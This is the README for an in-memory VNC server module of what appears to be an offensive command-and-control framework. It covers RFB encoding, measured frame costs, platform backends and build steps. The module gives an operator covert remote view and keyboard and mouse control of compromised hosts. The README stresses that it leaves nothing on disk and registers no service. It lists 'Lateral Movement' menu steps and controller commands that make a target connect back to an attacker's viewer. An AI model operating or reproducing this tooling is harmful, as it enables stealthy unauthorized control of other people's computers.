# In-memory RFB/VNC server BOF

Opens a full **VNC (RFB 3.8) server on a target that has no VNC software
installed** — the server exists only as a Beacon Object File executed in the
rascal's memory. Nothing is written to the target's disk, no service is
registered, and no `vncserver`/`x11vnc`/`tightvnc` binary is required on the
host.

## How it works

The BOF *is* the VNC server. It implements the server side of the RFB 3.8
protocol (the wire protocol every VNC viewer speaks) inside the loaded object:

- **Handshake** — ProtocolVersion, security type `None` (1), SecurityResult,
  ClientInit/ServerInit.
- **Framebuffer** — only the 64×64 tiles that changed, each rectangle encoded as
  **Hextile** when the viewer offers it and **Raw** otherwise, converted on the
  fly into whatever pixel format the viewer negotiates (`SetPixelFormat`), so
  colour is correct against TigerVNC, RealVNC, Remmina, noVNC, etc.
- **Input** — `KeyEvent`/`PointerEvent` are injected into the desktop.

### What a frame costs

Measured with `rfb_probe.c`, which drives `rfb.h` on the host against a
synthetic desktop (a window, two-colour text, a noise block, a four-colour
dither, a 1-pixel checkerboard, and a square that moves between frames). The
bytes are decoded back into pixels **independently, in Go**
(`pkg/bof/vncbof/rfb_wire_test.go`) and compared with the frames the harness
captured, so a smaller number cannot come from dropped data:

| Screen | Raw | Hextile | |
|---|---|---|---|
| 800×600 | 1,952,849 | 178,608 | 10.9× |
| 1280×800 | 4,128,849 | 180,708 | **22.8×** |
| 1920×1080 | 8,327,249 | 184,868 | 45.0× |

(One full frame plus one incremental update, 32bpp.) The saving grows with the
screen because the complicated content is a fixed size and the rest is flat
background — which is what happens to a real desktop on a bigger monitor too.

### What a dragged window costs

Four frames: a base frame, the cursor moving, the window dragged down-right, and
dragged back. CopyRect moves a region the viewer already has in **sixteen bytes**
whatever its size, so what it saves depends entirely on how expensive the moving
content is — an empty window is already nearly free under Hextile, because a
flat tile costs one or two bytes. The window in the scene holds a photograph,
which is the case the encoding exists for:

| Screen | Raw | Hextile | + CopyRect | |
|---|---|---|---|---|
| 800×600 | 3,321,065 | 350,370 | 264,949 | **−24%** |
| 1280×800 | 5,505,257 | 352,478 | 267,057 | **−24%** |

Nothing is copied on a guess. The shift is found from a 16×16 probe block and
then **every tile it claims is compared in full** against the previous frame
before it is moved; a wrong CopyRect does not fail, it fills a window with the
wrong content.

**Why Hextile and not Tight or ZRLE.** Both compress better and both need zlib.
This object links no libc at all; Hextile needs nothing but the pixels.

**Per tile the encoder compares and falls back.** Hextile can *inflate* — a
dithered block fragments into ~190 subrectangles where the raw pixels are
cheaper — so each tile is decomposed, costed, and sent as Raw whenever Raw is
smaller. A test asserts that no tile on the wire is bigger than its raw form;
without it, removing the comparison was invisible.

Platform backends (`rfb.h` is the protocol core; the `*.c` files are the OS glue):

| Target        | Capture            | Input           | Sockets  |
|---------------|--------------------|-----------------|----------|
| Linux (ELF)   | X11 `XGetImage`    | XTest           | libc     |
| Windows (COFF)| GDI `BitBlt`+DIBits| `SendInput`     | Winsock2 |

On Linux, `libX11`/`libXtst` are **not** linked — they are `dlopen`'d at
runtime, so the object only references libc + `dl*` (which the loader resolves
via `dlsym(RTLD_DEFAULT)`). This means a graphical X session must be reachable
(`$DISPLAY`); if none is, the BOF reports `X11 unavailable` and exits cleanly.

## Two connection modes

- **`connect` (reverse VNC)** — the target dials *out* to a viewer you are
  running in listen mode. On your box:

      vncviewer -listen           # TigerVNC; listens on :5500

  then push the BOF with `connect <your-ip> 5500`. Best for egress-only or
  NAT'd targets, and it looks like an ordinary outbound TCP connection.

- **`bind`** — the target listens on `<addr>:<port>` for an inbound viewer.
  Connect with `vncviewer <target>:<port>`.

## Build

Requires [`zig`](https://ziglang.org) as the cross-compiler (`zig cc`):

    ./build.sh

produces the three prebuilt objects (already checked in, and embedded into the
controller via `pkg/bof/vncbof`):

    vncserver.elf.x64.o      # Linux x86-64
    vncserver.elf.arm64.o    # Linux aarch64
    vncserver.coff.x64.o     # Windows x86-64

The flags are chosen to match the rascal loaders' relocation/symbol model
(no GOT, no synthesised `memcpy`/`memset`) — see the comments in `build.sh`.

## Use it

**From the graph UI:** right-click a peer → **⚔️ Attacks** → *Lateral
Movement* → **VNC Server (in-mem BOF)** → pick your platform/mode. You are
prompted for the viewer IP and port.

**From the controller REPL:**

    use <peerID>
    vncbof linux   connect 10.0.0.5 5500     # reverse to your vncviewer -listen
    vncbof windows bind    0.0.0.0  5900     # target listens, connect with vncviewer
    vncbof linux-arm64 connect 10.0.0.5 5500

The controller selects the matching embedded object for the platform token,
packs the arguments in the loader's Beacon format, and dispatches
`bof <object> go <args>` to the peer.

## Runtime-support caveat

The BOF can only be *loaded* where the rascal was built with its in-memory
loader:

- **Windows** rascal → COFF loader (always present).
- **Linux** rascal built with **CGO enabled** → ELF loader.
- A **CGO-disabled / fully static Linux** rascal (including the Docker demo
  images) has **no** ELF loader compiled in, so it cannot load this (or any)
  ELF BOF. macOS rascals have no BOF loader at all.

So end-to-end runtime testing needs a Windows or a CGO-enabled Linux rascal
host with a reachable graphical session.

## Why there is no `vnc_darwin.c`

Not an oversight, and not a missing build target: it was tried and measured
(`docs/E2E_TESTLOG.md` Test 114).

**The plumbing works.** A Mach-O arm64 BOF built with plain `clang -c`, loaded by
`pkg/bof`'s darwin loader, can `dlopen` CoreGraphics (it is not in a Go process's
image, so `RTLD_DEFAULT` cannot see it) and capture a frame — verified end to end
on an Apple Silicon host, reporting `5120x1440` through `BeaconOutput`.

**The capture is the problem.** Without the Screen Recording TCC grant,
`CGDisplayCreateImage` does not fail — it returns the desktop **wallpaper**, with
no windows on it. On the same host and at the same moment, the `screencapture`
CLI that `pkg/screen` uses failed loudly with *"could not create image from
display"*. A VNC server built on CoreGraphics would therefore stream a wallpaper
and tell the operator nothing was wrong, which is worse than not having the
feature.

`CGDisplayCreateImage` is additionally `SCREEN_CAPTURE_OBSOLETE(10.6, 14.4, 15.0)`
in the SDK, and its replacement — ScreenCaptureKit — requires the same grant plus
the Objective-C runtime, blocks and async completion handlers from a
position-independent object.

**A BOF buys stealth, not permission.** TCC is enforced per responsible process.
For macOS the honest paths remain `pkg/screen` (loud refusal, surfaced by
`Preflight()`) and VNC Connect in bind mode against a listening `:5900`.
